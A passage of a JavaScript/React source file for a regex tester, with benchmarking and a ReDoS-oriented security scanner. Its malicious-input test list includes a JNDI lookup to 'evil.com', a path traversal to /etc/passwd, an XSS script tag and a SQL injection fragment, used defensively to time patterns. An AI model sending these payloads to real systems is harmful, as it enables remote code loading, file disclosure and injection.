          pattern: '\\b(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\\.(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\\.(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\\.(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\\b',
          test: 'IPs: 192.168.1.1, 256.0.0.1',
          matches: ['192.168.1.1'],
          description: 'Matches valid IP addresses only'
        }
      ],
      notes: 'Validates octet ranges (0-255)',
      usage: 'IP address validation'
    }
  ]
};

// Performance Benchmarking Hook
const usePerformanceBenchmark = () => {
  const STORAGE_KEYS = {
    BENCHMARK_HISTORY: 'regex-benchmark-history',
    BENCHMARK_CONFIG: 'regex-benchmark-config'
  };

  // Generate test data of different sizes and complexities
  const generateTestData = useCallback((size, complexity = 'medium') => {
    const sizeMap = {
      '1KB': 1000,
      '10KB': 10000,
      '100KB': 100000,
      '1MB': 1000000
    };

    const complexityMap = {
      'simple': {
        words: ['hello', 'world', 'test', 'data', 'regex'],
        patterns: ['hello', 'test', 'data']
      },
      'medium': {
        words: ['email@example.com', '123-456-7890', 'https://example.com', 'user_name', 'test123'],
        patterns: ['\\w+@\\w+\\.\\w+', '\\d{3}-\\d{3}-\\d{4}', 'https?://[^\\s]+']
      },
      'complex': {
        words: [
          'complicated@email-domain.co.uk',
          '+1-800-555-0199',
          'https://sub.domain.co.uk/path?query=string',
          'very_complex_string_123_ABC'
        ],
        patterns: [
          '^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}$',
          '^\\+?\\d{1,4}?[-.\\s]?\\(?\\d{1,3}?\\)?[-.\\s]?\\d{1,4}[-.\\s]?\\d{1,4}[-.\\s]?\\d{1,9}$',
          'https?:\\/\\/(?:www\\.)?[-a-zA-Z0-9@:%._\\+~#=]{1,256}\\.[a-zA-Z0-9()]{1,6}\\b(?:[-a-zA-Z0-9()@:%_\\+.~#?&\\/=]*)'
        ]
      }
    };

    const bytes = sizeMap[size] || 1000;
    const config = complexityMap[complexity] || complexityMap.medium;
    
    let text = '';
    while (text.length < bytes) {
      const randomWord = config.words[Math.floor(Math.random() * config.words.length)];
      text += randomWord + ' ';
    }
    
    return text.substring(0, bytes);
  }, []);

  // Measure single pattern performance
  const measurePatternPerformance = useCallback(async (pattern, testText, flags, iterations = 1000) => {
    const results = {
      pattern,
      flags,
      iterations,
      executionTimes: [],
      memoryUsage: [],
      matchCounts: [],
      error: null
    };

    try {
      const regex = new RegExp(pattern, flags);
      
      // Warmup runs
      for (let i = 0; i < 10; i++) {
        regex.test(testText);
      }

      // Performance measurement
      for (let i = 0; i < iterations; i++) {
        const startTime = performance.now();
        const startMemory = performance.memory ? performance.memory.usedJSHeapSize : 0;
        
        const matches = testText.match(regex);
        
        const endTime = performance.now();
        const endMemory = performance.memory ? performance.memory.usedJSHeapSize : 0;

        results.executionTimes.push(endTime - startTime);
        results.memoryUsage.push(endMemory - startMemory);
        results.matchCounts.push(matches ? matches.length : 0);

        // Small delay to prevent UI blocking
        if (i % 100 === 0) {
          await new Promise(resolve => setTimeout(resolve, 0));
        }
      }

      // Calculate statistics
      results.stats = calculateStatistics(results);
      
    } catch (error) {
      results.error = error.message;
    }

    return results;
  }, []);

  // Calculate performance statistics
  const calculateStatistics = (results) => {
    const times = results.executionTimes;
    const memory = results.memoryUsage;
    const matches = results.matchCounts;

    const stats = {
      // Time statistics (ms)
      avgTime: times.reduce((a, b) => a + b, 0) / times.length,
      minTime: Math.min(...times),
      maxTime: Math.max(...times),
      totalTime: times.reduce((a, b) => a + b, 0),
      
      // Memory statistics (bytes)
      avgMemory: memory.reduce((a, b) => a + b, 0) / memory.length,
      maxMemory: Math.max(...memory),
      totalMemory: memory.reduce((a, b) => a + b, 0),
      
      // Match statistics
      avgMatches: matches.reduce((a, b) => a + b, 0) / matches.length,
      totalMatches: matches.reduce((a, b) => a + b, 0),
      
      // Performance metrics
      operationsPerSecond: 0,
      memoryEfficiency: 0,
      stability: 0
    };

    // Calculate derived metrics
    stats.operationsPerSecond = stats.avgTime > 0 ? (1000 / stats.avgTime) * stats.iterations : 0;
    stats.memoryEfficiency = stats.totalMatches > 0 ? stats.totalMatches / stats.totalMemory : 0;
    stats.stability = stats.avgTime > 0 ? (stats.maxTime - stats.minTime) / stats.avgTime : 1;

    // Calculate percentiles
    const sortedTimes = [...times].sort((a, b) => a - b);
    stats.p50 = sortedTimes[Math.floor(sortedTimes.length * 0.5)];
    stats.p95 = sortedTimes[Math.floor(sortedTimes.length * 0.95)];
    stats.p99 = sortedTimes[Math.floor(sortedTimes.length * 0.99)];

    return stats;
  };

  // Run comprehensive benchmark
  const runComprehensiveBenchmark = useCallback(async (patterns, testConfig, onProgress) => {
    const results = [];
    const totalTests = patterns.length * testConfig.testTextSizes.length * testConfig.complexityLevels.length;
    let completedTests = 0;

    for (const patternData of patterns) {
      const patternResults = {
        pattern: patternData.pattern,
        name: patternData.name || 'Unnamed Pattern',
        flags: patternData.flags || 'g',
        tests: []
      };

      for (const size of testConfig.testTextSizes) {
        for (const complexity of testConfig.complexityLevels) {
          if (onProgress) {
            onProgress({
              currentTest: `${patternData.name || patternData.pattern} - ${size} - ${complexity}`,
              progress: (completedTests / totalTests) * 100
            });
          }

          const testText = generateTestData(size, complexity.toLowerCase());
          const testResult = await measurePatternPerformance(
            patternData.pattern,
            testText,
            patternData.flags || 'g',
            testConfig.iterations
          );

          patternResults.tests.push({
            size,
            complexity,
            testTextLength: testText.length,
            ...testResult
          });

          completedTests++;
          
          // Yield to UI
          await new Promise(resolve => setTimeout(resolve, 10));
        }
      }

      // Calculate overall pattern statistics
      patternResults.overallStats = calculateOverallStats(patternResults.tests);
      results.push(patternResults);
    }

    return results;
  }, [generateTestData, measurePatternPerformance]);

  // Calculate overall statistics for a pattern
  const calculateOverallStats = (tests) => {
    const allStats = tests.map(test => test.stats).filter(Boolean);
    
    if (allStats.length === 0) return null;

    return {
      avgTime: allStats.reduce((sum, stat) => sum + stat.avgTime, 0) / allStats.length,
      avgMemory: allStats.reduce((sum, stat) => sum + stat.avgMemory, 0) / allStats.length,
      avgOperationsPerSecond: allStats.reduce((sum, stat) => sum + stat.operationsPerSecond, 0) / allStats.length,
      worstCaseTime: Math.max(...allStats.map(stat => stat.maxTime)),
      bestCaseTime: Math.min(...allStats.map(stat => stat.minTime)),
      stability: allStats.reduce((sum, stat) => sum + stat.stability, 0) / allStats.length
    };
  };

  // Compare multiple patterns
  const comparePatterns = (benchmarkResults) => {
    const comparison = benchmarkResults.map(result => ({
      pattern: result.pattern,
      name: result.name,
      overallStats: result.overallStats,
      tests: result.tests
    }));

    // Sort by performance (lower average time is better)
    comparison.sort((a, b) => a.overallStats.avgTime - b.overallStats.avgTime);

    // Add ranking and performance difference
    comparison.forEach((item, index) => {
      item.rank = index + 1;
      if (index > 0) {
        const bestTime = comparison[0].overallStats.avgTime;
        item.performanceDifference = ((item.overallStats.avgTime - bestTime) / bestTime) * 100;
      } else {
        item.performanceDifference = 0;
      }
    });

    return comparison;
  };

  // Save benchmark results to history
  const saveToHistory = useCallback((results) => {
    try {
      const history = JSON.parse(localStorage.getItem(STORAGE_KEYS.BENCHMARK_HISTORY) || '[]');
      const benchmarkRecord = {
        id: `benchmark-${Date.now()}`,
        timestamp: new Date().toISOString(),
        results,
        config: JSON.parse(localStorage.getItem(STORAGE_KEYS.BENCHMARK_CONFIG) || '{}')
      };
      
      history.unshift(benchmarkRecord);
      // Keep only last 50 benchmarks
      localStorage.setItem(STORAGE_KEYS.BENCHMARK_HISTORY, JSON.stringify(history.slice(0, 50)));
      
      return history;
    } catch (error) {
      console.error('Error saving benchmark history:', error);
      return [];
    }
  }, []);

  // Load benchmark history
  const loadHistory = useCallback(() => {
    try {
      return JSON.parse(localStorage.getItem(STORAGE_KEYS.BENCHMARK_HISTORY) || '[]');
    } catch (error) {
      console.error('Error loading benchmark history:', error);
      return [];
    }
  }, []);

  // Clear benchmark history
  const clearHistory = useCallback(() => {
    localStorage.removeItem(STORAGE_KEYS.BENCHMARK_HISTORY);
    return [];
  }, []);

  // Export benchmark data
  const exportBenchmarkData = (results) => {
    const exportData = {
      exportDate: new Date().toISOString(),
      version: '1.0',
      results,
      summary: generateBenchmarkSummary(results)
    };

    const blob = new Blob([JSON.stringify(exportData, null, 2)], { 
      type: 'application/json' 
    });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `regex-benchmark-${new Date().toISOString().split('T')[0]}.json`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
  };

  // Generate benchmark summary
  const generateBenchmarkSummary = (results) => {
    const summary = {
      totalPatterns: results.length,
      totalTests: results.reduce((sum, result) => sum + result.tests.length, 0),
      bestPerforming: null,
      mostStable: null,
      mostEfficient: null
    };

    if (results.length > 0) {
      summary.bestPerforming = results.reduce((best, current) => 
        current.overallStats.avgTime < best.overallStats.avgTime ? current : best
      );

      summary.mostStable = results.reduce((best, current) => 
        current.overallStats.stability < best.overallStats.stability ? current : best
      );

      summary.mostEfficient = results.reduce((best, current) => 
        current.overallStats.avgOperationsPerSecond > best.overallStats.avgOperationsPerSecond ? current : best
      );
    }

    return summary;
  };

  return {
    generateTestData,
    measurePatternPerformance,
    runComprehensiveBenchmark,
    comparePatterns,
    saveToHistory,
    loadHistory,
    clearHistory,
    exportBenchmarkData
  };
};

// Security Scanner Hook
const useSecurityScanner = () => {
  // Known dangerous patterns and ReDoS vulnerabilities
  const securityRules = {
    redos: [
      {
        id: 'nested-quantifiers',
        name: 'Nested Quantifiers',
        description: 'Nested quantifiers can cause exponential backtracking',
        pattern: /(.*)*|(.+)+|(.+)*|(.*)+/,
        severity: 'high',
        mitigation: 'Use atomic groups or possessive quantifiers'
      },
      {
        id: 'exponential-backtracking',
        name: 'Exponential Backtracking',
        description: 'Patterns with overlapping alternations',
        pattern: /(a|a)*|(a|b)*|(x|y)*/,
        severity: 'high',
        mitigation: 'Simplify alternations or use character classes'
      },
      {
        id: 'polynomial-redos',
        name: 'Polynomial ReDoS',
        description: 'Patterns with quadratic time complexity',
        pattern: /(a+)+b/,
        severity: 'medium',
        mitigation: 'Avoid nested quantifiers on overlapping patterns'
      }
    ],
    
    evilRegex: [
      {
        id: 'evil-grouping',
        name: 'Evil Grouping',
        description: 'Complex grouping with quantifiers',
        pattern: /^(a+)+$/,
        severity: 'critical',
        mitigation: 'Rewrite pattern to avoid catastrophic backtracking'
      },
      {
        id: 'evil-alternation',
        name: 'Evil Alternation',
        description: 'Exponential alternation patterns',
        pattern: /^(a|a)*$/,
        severity: 'critical',
        mitigation: 'Use character classes instead of alternation'
      },
      {
        id: 'evil-repetition',
        name: 'Evil Repetition',
        description: 'Multiple repetition on complex patterns',
        pattern: /^((a)*)*$/,
        severity: 'critical',
        mitigation: 'Limit repetition depth or use atomic groups'
      }
    ],

    performance: [
      {
        id: 'greedy-quantifiers',
        name: 'Greedy Quantifiers',
        description: 'Greedy quantifiers on large inputs',
        pattern: /.*/,
        severity: 'low',
        mitigation: 'Use lazy quantifiers or more specific patterns'
      },
      {
        id: 'complex-lookaround',
        name: 'Complex Lookaround',
        description: 'Multiple complex lookarounds',
        pattern: /(?=.*a)(?=.*b)(?=.*c)/,
        severity: 'medium',
        mitigation: 'Simplify lookarounds or split into multiple patterns'
      },
      {
        id: 'excessive-backreferences',
        name: 'Excessive Backreferences',
        description: 'Many backreferences in complex patterns',
        pattern: /(.)\1\2\3\4/,
        severity: 'medium',
        mitigation: 'Reduce backreferences or simplify pattern'
      }
    ],

    injection: [
      {
        id: 'eval-pattern',
        name: 'Dynamic Pattern Evaluation',
        description: 'Potential for code injection in dynamic patterns',
        pattern: /eval\(|new RegExp\(|Function\(/,
        severity: 'critical',
        mitigation: 'Avoid dynamic regex construction with user input'
      },
      {
        id: 'user-input-pattern',
        name: 'User Input in Patterns',
        description: 'Using unsanitized user input in patterns',
        pattern: null, // Special case, checked separately
        severity: 'high',
        mitigation: 'Always sanitize and validate user input for regex'
      }
    ],

    complexity: [
      {
        id: 'high-complexity',
        name: 'High Complexity Pattern',
        description: 'Pattern with high computational complexity',
        pattern: /(\w+ ){10,}/,
        severity: 'medium',
        mitigation: 'Simplify pattern or add timeouts'
      },
      {
        id: 'deep-nesting',
        name: 'Deep Nesting',
        description: 'Deeply nested groups',
        pattern: /(((((.+)))))/,
        severity: 'medium',
        mitigation: 'Reduce nesting depth'
      },
      {
        id: 'long-alternation',
        name: 'Long Alternation Chain',
        description: 'Very long alternation chains',
        pattern: /(a|b|c|d|e|f|g|h|i|j|k|l|m|n|o|p|q|r|s|t|u|v|w|x|y|z)/,
        severity: 'low',
        mitigation: 'Use character classes [a-z] instead'
      }
    ]
  };

  // Analyze pattern for security vulnerabilities
  const analyzePatternS = useCallback((pattern, flags = '', testText = '') => {
    const vulnerabilities = [];
    const warnings = [];
    const recommendations = [];

    if (!pattern || pattern.length === 0) {
      return { vulnerabilities, warnings, recommendations, riskLevel: 'None' };
    }

    // Check for ReDoS vulnerabilities
    securityRules.redos.forEach(rule => {
      if (rule.pattern.test(pattern)) {
        vulnerabilities.push({
          ...rule,
          category: 'redos',
          detectedPattern: pattern.match(rule.pattern)?.[0] || pattern
        });
      }
    });

    // Check for evil regex patterns
    securityRules.evilRegex.forEach(rule => {
      if (rule.pattern.test(pattern)) {
        vulnerabilities.push({
          ...rule,
          category: 'evil-regex',
          detectedPattern: pattern.match(rule.pattern)?.[0] || pattern
        });
      }
    });

    // Check for performance issues
    securityRules.performance.forEach(rule => {
      if (rule.pattern && rule.pattern.test(pattern)) {
        warnings.push({
          ...rule,
          category: 'performance',
          detectedPattern: pattern.match(rule.pattern)?.[0] || pattern
        });
      }
    });

    // Check for complexity issues
    securityRules.complexity.forEach(rule => {
      if (rule.pattern && rule.pattern.test(pattern)) {
        warnings.push({
          ...rule,
          category: 'complexity',
          detectedPattern: pattern.match(rule.pattern)?.[0] || pattern
        });
      }
    });

    // Special checks that don't use regex patterns
    performSpecialChecks(pattern, flags, testText, vulnerabilities, warnings);

    // Generate recommendations based on findings
    generateRecommendations(pattern, vulnerabilities, warnings, recommendations);

    // Calculate overall risk level
    const riskLevel = calculateRiskLevel(vulnerabilities, warnings);

    return {
      vulnerabilities,
      warnings,
      recommendations,
      riskLevel
    };
  }, []);

  // Perform special security checks
  const performSpecialChecks = (pattern, flags, testText, vulnerabilities, warnings) => {
    // Check for user input in patterns (simulated)
    if (pattern.includes('${') || pattern.includes('{{')) {
      vulnerabilities.push({
        id: 'template-injection',
        name: 'Template Injection Risk',
        description: 'Pattern contains template-like syntax that might indicate user input',
        severity: 'high',
        category: 'injection',
        mitigation: 'Avoid embedding user input directly into regex patterns',
        detectedPattern: pattern
      });
    }

    // Check for extremely long patterns
    if (pattern.length > 1000) {
      warnings.push({
        id: 'pattern-length',
        name: 'Very Long Pattern',
        description: `Pattern is ${pattern.length} characters long, which may indicate complexity issues`,
        severity: 'medium',
        category: 'complexity',
        mitigation: 'Consider breaking the pattern into smaller, manageable parts',
        detectedPattern: pattern.substring(0, 100) + '...'
      });
    }

    // Check for excessive use of lookarounds
    const lookaroundCount = (pattern.match(/\(\?[=!<]/g) || []).length;
    if (lookaroundCount > 5) {
      warnings.push({
        id: 'excessive-lookarounds',
        name: 'Excessive Lookarounds',
        description: `Pattern contains ${lookaroundCount} lookaround assertions`,
        severity: 'medium',
        category: 'performance',
        mitigation: 'Reduce the number of lookarounds or optimize their usage',
        detectedPattern: `${lookaroundCount} lookaround assertions`
      });
    }

    // Check for nested quantifiers depth
    const nestingDepth = calculateNestingDepth(pattern);
    if (nestingDepth > 3) {
      warnings.push({
        id: 'deep-nesting-custom',
        name: 'Deep Nesting Detected',
        description: `Pattern has nesting depth of ${nestingDepth} levels`,
        severity: 'medium',
        category: 'complexity',
        mitigation: 'Reduce nesting depth to improve performance and readability',
        detectedPattern: `Nesting depth: ${nestingDepth}`
      });
    }

    // Check for polynomial time patterns
    if (isPolynomialTimePattern(pattern)) {
      vulnerabilities.push({
        id: 'polynomial-time',
        name: 'Polynomial Time Pattern',
        description: 'Pattern may exhibit polynomial time complexity with certain inputs',
        severity: 'high',
        category: 'redos',
        mitigation: 'Rewrite pattern to ensure linear time complexity',
        detectedPattern: pattern
      });
    }
  };

  // Calculate nesting depth of pattern
  const calculateNestingDepth = (pattern) => {
    let depth = 0;
    let maxDepth = 0;
    let inCharClass = false;

    for (let i = 0; i < pattern.length; i++) {
      const char = pattern[i];
      
      if (char === '[' && pattern[i-1] !== '\\') {
        inCharClass = true;
      } else if (char === ']' && pattern[i-1] !== '\\') {
        inCharClass = false;
      } else if (char === '(' && pattern[i-1] !== '\\' && !inCharClass) {
        if (pattern[i+1] !== '?') {
          depth++;
          maxDepth = Math.max(maxDepth, depth);
        }
      } else if (char === ')' && pattern[i-1] !== '\\' && !inCharClass) {
        depth = Math.max(0, depth - 1);
      }
    }

    return maxDepth;
  };

  // Check for polynomial time patterns
  const isPolynomialTimePattern = (pattern) => {
    // Patterns with nested quantifiers on overlapping subpatterns
    const polyPatterns = [
      /(.*){2,}/,
      /(.+){3,}/,
      /(\w*){2,}/,
      /([^ ]*){2,}/
    ];

    return polyPatterns.some(polyPattern => polyPattern.test(pattern));
  };

  // Generate security recommendations
  const generateRecommendations = (pattern, vulnerabilities, warnings, recommendations) => {
    const hasRedos = vulnerabilities.some(v => v.category === 'redos');
    const hasEvilRegex = vulnerabilities.some(v => v.category === 'evil-regex');
    const hasPerformanceIssues = warnings.some(w => w.category === 'performance');
    const hasComplexityIssues = warnings.some(w => w.category === 'complexity');

    if (hasRedos || hasEvilRegex) {
      recommendations.push({
        id: 'atomic-groups',
        title: 'Use Atomic Groups',
        description: 'Replace vulnerable groups with atomic groups to prevent backtracking',
        example: 'Change (.*)* to (?>.*)*',
        priority: 'high',
        category: 'redos'
      });

      recommendations.push({
        id: 'timeout-implementation',
        title: 'Implement Timeout',
        description: 'Add execution timeout for regex matching in production',
        example: 'Use libraries that support timeout or implement worker threads',
        priority: 'high',
        category: 'general'
      });
    }

    if (hasPerformanceIssues) {
      recommendations.push({
        id: 'specific-patterns',
        title: 'Use More Specific Patterns',
        description: 'Replace generic patterns with more specific ones to improve performance',
        example: 'Use \\d+ instead of .*?\\d',
        priority: 'medium',
        category: 'performance'
      });
    }

    if (hasComplexityIssues) {
      recommendations.push({
        id: 'simplify-pattern',
        title: 'Simplify Pattern',
        description: 'Break complex patterns into multiple simpler patterns',
        example: 'Split validation into multiple steps',
        priority: 'medium',
        category: 'complexity'
      });
    }

    // Always include general security recommendations
    recommendations.push({
      id: 'input-validation',
      title: 'Validate Input Size',
      description: 'Limit input size to prevent resource exhaustion attacks',
      example: 'Reject inputs longer than reasonable limits',
      priority: 'medium',
      category: 'general'
    });

    recommendations.push({
      id: 'testing',
      title: 'Test with Malicious Inputs',
      description: 'Test patterns with various inputs including edge cases',
      example: 'Use fuzzing tools to test pattern resilience',
      priority: 'low',
      category: 'testing'
    });
  };

  // Calculate overall risk level
  const calculateRiskLevel = (vulnerabilities, warnings) => {
    const criticalCount = vulnerabilities.filter(v => v.severity === 'critical').length;
    const highCount = vulnerabilities.filter(v => v.severity === 'high').length;
    const mediumCount = vulnerabilities.filter(v => v.severity === 'medium').length +
                       warnings.filter(w => w.severity === 'medium').length;

    if (criticalCount > 0) return 'Critical';
    if (highCount > 0) return 'High';
    if (mediumCount > 0) return 'Medium';
    if (warnings.length > 0) return 'Low';
    return 'None';
  };

  // Perform deep security analysis with timeout
  const performDeepAnalysis = useCallback(async (pattern, flags, testText) => {
    return new Promise((resolve) => {
      const timeoutId = setTimeout(() => {
        resolve(analyzePatternS(pattern, flags, testText));
      }, 1000); // 1 second timeout for analysis

      // Run analysis (this could be moved to a web worker in production)
      const result = analyzePatternS(pattern, flags, testText);
      clearTimeout(timeoutId);
      resolve(result);
    });
  }, [analyzePatternS]);

  // Test pattern with malicious inputs
  const testWithMaliciousInputs = useCallback(async (pattern, flags) => {
    const maliciousInputs = [
      'a' + 'a'.repeat(1000), // Long repeated characters
      'a' + 'b'.repeat(500) + 'a', // Mixed long string
      '', // Empty string
      ' ', // Single space
      '\n\t\r', // Whitespace variations
      '${jndi:ldap://evil.com}', // Injection attempt
      '../../etc/passwd', // Path traversal
      '<script>alert("xss")</script>', // XSS attempt
      ' OR 1=1--', // SQL injection
      '%s%s%s%s%s' // Format string
    ];

    const results = [];

    for (const input of maliciousInputs) {
      try {
        const regex = new RegExp(pattern, flags);
        const startTime = performance.now();
        const match = regex.test(input);
        const endTime = performance.now();
        const executionTime = endTime - startTime;

        results.push({
          input: input.substring(0, 50) + (input.length > 50 ? '...' : ''),
          match,
          executionTime,
          safe: executionTime < 100 // Consider safe if under 100ms
        });

        // If execution takes too long, stop testing
        if (executionTime > 1000) {
          results.push({
            input: 'TIMEOUT - stopping further tests',
            match: false,
            executionTime: 1000,
            safe: false
          });
          break;
        }
      } catch (error) {
        results.push({
          input: input.substring(0, 50) + '...',
          match: false,
          executionTime: 0,
          safe: false,
          error: error.message
        });
      }
    }

    return results;
  }, []);

  // Save scan history
  const saveScanHistory = useCallback((scanResult) => {
    const history = JSON.parse(localStorage.getItem('regex-security-scans') || '[]');
    const scanRecord = {
      id: `scan-${Date.now()}`,
      timestamp: new Date().toISOString(),
      pattern: scanResult.pattern,
      riskLevel: scanResult.riskLevel,
      vulnerabilityCount: scanResult.vulnerabilities.length,
      warningCount: scanResult.warnings.length,
      details: scanResult
    };

    history.unshift(scanRecord);
    // Keep only last 20 scans
    localStorage.setItem('regex-security-scans', JSON.stringify(history.slice(0, 20)));

    return history;
  }, []);

  // Load scan history
  const loadScanHistory = useCallback(() => {
    try {
      return JSON.parse(localStorage.getItem('regex-security-scans') || '[]');
    } catch (error) {
      console.error('Error loading scan history:', error);
      return [];
    }
  }, []);

  // Clear scan history
  const clearScanHistory = useCallback(() => {
    localStorage.removeItem('regex-security-scans');
    return [];
  }, []);

  // Export security report
  const exportSecurityReport = (scanResult) => {
    const report = {
      generatedAt: new Date().toISOString(),
      pattern: scanResult.pattern,
      flags: scanResult.flags,
      riskLevel: scanResult.riskLevel,
      summary: {
        totalVulnerabilities: scanResult.vulnerabilities.length,
        totalWarnings: scanResult.warnings.length,
        totalRecommendations: scanResult.recommendations.length
      },
      vulnerabilities: scanResult.vulnerabilities,
      warnings: scanResult.warnings,
      recommendations: scanResult.recommendations,
      maliciousInputTests: scanResult.maliciousInputTests || []
    };

    const blob = new Blob([JSON.stringify(report, null, 2)], { 
      type: 'application/json' 
    });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `regex-security-scan-${new Date().toISOString().split('T')[0]}.json`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
  };

  return {
    analyzePatternS,
    performDeepAnalysis,
    testWithMaliciousInputs,
    saveScanHistory,
    loadScanHistory,
    clearScanHistory,
    exportSecurityReport,
    securityRules
  };
};

const RegexGenerator = () => {
  const [pattern, setPattern] = useState('');
  const [testText, setTestText] = useState('');
  const [matches, setMatches] = useState([]);
  const [error, setError] = useState('');
  const [flags, setFlags] = useState({
    global: true,
    caseInsensitive: false,
    multiline: false,
    dotAll: false
  });
  const [presetPatterns, setPresetPatterns] = useState([]);
  const [explanation, setExplanation] = useState('');
  
  // Enhanced Test Cases State
  const [testCases, setTestCases] = useState([]);
  const [testResults, setTestResults] = useState({
    total: 0,
    passed: 0,
    failed: 0,
    successRate: 0
  });
  const [bulkTestInput, setBulkTestInput] = useState('');
  const [isTesting, setIsTesting] = useState(false);

  // Live Preview State
  const [livePreview, setLivePreview] = useState({
    enabled: true,
    highlightedText: '',
    matchCount: 0,
    isProcessing: false,
    lastUpdate: 0
  });

  // Smart Suggestions State
  const [suggestions, setSuggestions] = useState([]);
  const [showSuggestions, setShowSuggestions] = useState(true);
  const [codeSnippets, setCodeSnippets] = useState({
    javascript: '',
    python: '',
    java: '',
    csharp: '',
    php: '',
    go: '',
    rust: ''
  });
  const [selectedLanguage, setSelectedLanguage] = useState('javascript');
  const [codeOptions, setCodeOptions] = useState({
    includeComments: true,
    includeExample: true,
    functionName: 'validatePattern',
    variableName: 'pattern'
  });
  const [generatedFunctions, setGeneratedFunctions] = useState({
    validate: true,
    find: true,
    replace: true,
    split: true
  });
  const [matchStats, setMatchStats] = useState({
        totalMatches: 0,
        uniqueMatches: 0,
        averageMatchLength: 0,
        matchLengthDistribution: {},
        executionTime: 0,
        matchPositions: [],
        groupStats: {},
        performance: {
           matchesPerSecond: 0,
           memoryUsage: 0,
          complexity: 'Low'
        }
  });

  const [realTimeStats, setRealTimeStats] = useState({
      isMonitoring: false,
      matchHistory: [],
      peakMatches: 0,
      currentRate: 0
  });

  const [complexityAnalysis, setComplexityAnalysis] = useState({
  overallScore: 0,
  complexityLevel: 'Low',
  performanceRisk: 'Low',
  readabilityScore: 0,
  optimizationSuggestions: [],
  patternBreakdown: {
    quantifiers: 0,
    groups: 0,
    alternations: 0,
    lookarounds: 0,
    characterClasses: 0,
    anchors: 0,
    escapes: 0
  },
  performanceMetrics: {
    worstCaseComplexity: 'O(n)',
    backtrackingRisk: 'Low',
    memoryUsage: 'Low'
  },
  patternStructure: {
    nestingDepth: 0,
    longestAlternation: 0,
    quantifierChains: 0
  }
});
   const [usageAnalytics, setUsageAnalytics] = useState({
  patternHistory: [],
  performanceHistory: [],
  commonMistakes: [],
  patternCategories: {},
  usageStats: {
    totalTests: 0,
    successfulTests: 0,
    failedTests: 0,
    averageComplexity: 0,
    mostUsedPattern: '',
    peakUsageTime: ''
  }
});

const [learningProgress, setLearningProgress] = useState({
  userLevel: 'Beginner',
  totalPoints: 0,
  completedChallenges: 0,
  streak: 0,
  lastActivity: null,
  skillMatrix: {
    basicSyntax: { level: 1, points: 0, completed: [] },
    quantifiers: { level: 1, points: 0, completed: [] },
    characterClasses: { level: 1, points: 0, completed: [] },
    groups: { level: 1, points: 0, completed: [] },
    lookarounds: { level: 1, points: 0, completed: [] },
    anchors: { level: 1, points: 0, completed: [] },
    flags: { level: 1, points: 0, completed: [] }
  },
  learningPath: [],
  achievements: [],
  practiceHistory: []
});

const [showLearningPanel, setShowLearningPanel] = useState(false);
const [currentChallenge, setCurrentChallenge] = useState(null);

  const [analyticsView, setAnalyticsView] = useState('overview');
  const [timeRange, setTimeRange] = useState('7d'); // 7d, 30d, all
  const [shortcutsEnabled, setShortcutsEnabled] = useState(true);
  const [showShortcutsHelp, setShowShortcutsHelp] = useState(false);
  const [showCheatSheet, setShowCheatSheet] = useState(false);
  const [cheatSheetSearch, setCheatSheetSearch] = useState('');
  const [selectedCategory, setSelectedCategory] = useState('all');
  const [performanceBenchmark, setPerformanceBenchmark] = useState({
  isRunning: false,
  results: [],
  currentTest: null,
  progress: 0,
  testConfig: {
    iterations: 1000,
    testTextSizes: ['1KB', '10KB', '100KB'],
    complexityLevels: ['Simple', 'Medium', 'Complex'],
    warmupRuns: 10
  },
  comparisonData: [],
  historicalData: []
});

const [benchmarkView, setBenchmarkView] = useState('quick');
const [selectedPatterns, setSelectedPatterns] = useState([]);
const [securityScan, setSecurityScan] = useState({
  isScanning: false,
  vulnerabilities: [],
  warnings: [],
  recommendations: [],
  scanHistory: [],
  riskLevel: 'None',
  lastScan: null
});

const [showSecurityReport, setShowSecurityReport] = useState(false);

  const { compatibility, analyzeCompatibility } = useRegexSyntaxCompatibility();
  const { calculateStatistics, calculateRealTimeStats, estimatePatternComplexity } = useMatchStatistics();
  const { analyzePattern: analyzePatternComplexity, getComplexityColor, getRiskColor } = usePatternComplexityAnalyzer();
  const { 
  loadProgress, 
  saveProgress, 
  recordPractice, 
  completeChallenge,
  getRecommendedChallenges,
  getProgressStats,
  learningChallenges,
  resetProgress,
  achievements
} = useLearningProgressTracker();
 const {
  generateTestData,
  measurePatternPerformance,
  runComprehensiveBenchmark,
  comparePatterns,
  saveToHistory,
  loadHistory,
  clearHistory,
  exportBenchmarkData
} = usePerformanceBenchmark();
const {
  analyzePatternS,
  performDeepAnalysis,
  testWithMaliciousInputs,
  saveScanHistory,
  loadScanHistory,
  clearScanHistory,
  exportSecurityReport,
  securityRules
} = useSecurityScanner();

const useKeyboardShortcuts = () => {
  const [activeShortcuts, setActiveShortcuts] = useState(new Set());

  // Define all keyboard shortcuts
  const shortcuts = {
    // Navigation & UI
    '?': { action: 'toggle-help', description: 'Show/hide keyboard shortcuts help' },
    'Escape': { action: 'close-modals', description: 'Close all modals and panels' },
    
    // Pattern Operations
    'Ctrl+s': { action: 'save-pattern', description: 'Save current pattern' },
    'Ctrl+Shift+s': { action: 'save-pattern-as', description: 'Save pattern as new' },
    'Ctrl+o': { action: 'load-pattern', description: 'Load saved pattern' },
    'Ctrl+n': { action: 'new-pattern', description: 'Create new pattern' },
    'Ctrl+d': { action: 'duplicate-pattern', description: 'Duplicate current pattern' },
    
    // Testing & Execution
    'F5': { action: 'run-test', description: 'Run regex test' },
    'Ctrl+Enter': { action: 'run-test', description: 'Run regex test' },
    'Ctrl+Shift+Enter': { action: 'run-all-tests', description: 'Run all test cases' },
    'F8': { action: 'toggle-live-preview', description: 'Toggle live preview' },
    
    // Code Generation
    'Ctrl+g': { action: 'generate-code', description: 'Generate code snippets' },
    'Ctrl+Shift+g': { action: 'copy-code', description: 'Copy generated code' },
    
    // Focus Management
    'Ctrl+1': { action: 'focus-pattern', description: 'Focus pattern input' },
    'Ctrl+2': { action: 'focus-test-text', description: 'Focus test text area' },
